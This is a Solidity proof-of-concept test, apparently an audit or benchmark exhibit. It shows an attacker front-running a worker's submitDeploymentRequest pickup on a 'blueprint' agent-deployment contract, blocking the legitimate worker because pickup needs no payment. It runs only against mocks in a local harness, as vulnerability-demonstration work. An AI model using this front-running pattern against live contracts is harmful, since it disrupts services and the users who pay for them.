// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9_L09_r1 is ExhibitHarness {
    address constant VICTIM = address(0xB0B);
    address constant WORKER = address(0x1234);
    address constant ATTACKER = address(0xBAD);

    function _setup() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createRequest(bytes32 pid, string memory proposal, string memory url) internal returns (bytes32) {
        vm.prank(VICTIM);
        return blueprint.createAgentWithToken(pid, proposal, dummyAddress, url, address(mockToken));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _attacker(ATTACKER);

        _setup();

        bytes32 pid1 = keccak256("pid1");
        bytes32 req1 = _createRequest(pid1, "proposal1", "https://server1");

        vm.prank(WORKER);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        assertTrue(okBefore, "legit worker should pick up open request");

        bytes32 pid2 = keccak256("pid2");
        bytes32 req2 = _createRequest(pid2, "proposal2", "https://server2");

        // attacker front-runs the worker's pickup; no payment is required at pickup
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        vm.prank(WORKER);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        assertFalse(okAfter, "legit worker should be blocked after front-run");
    }
}
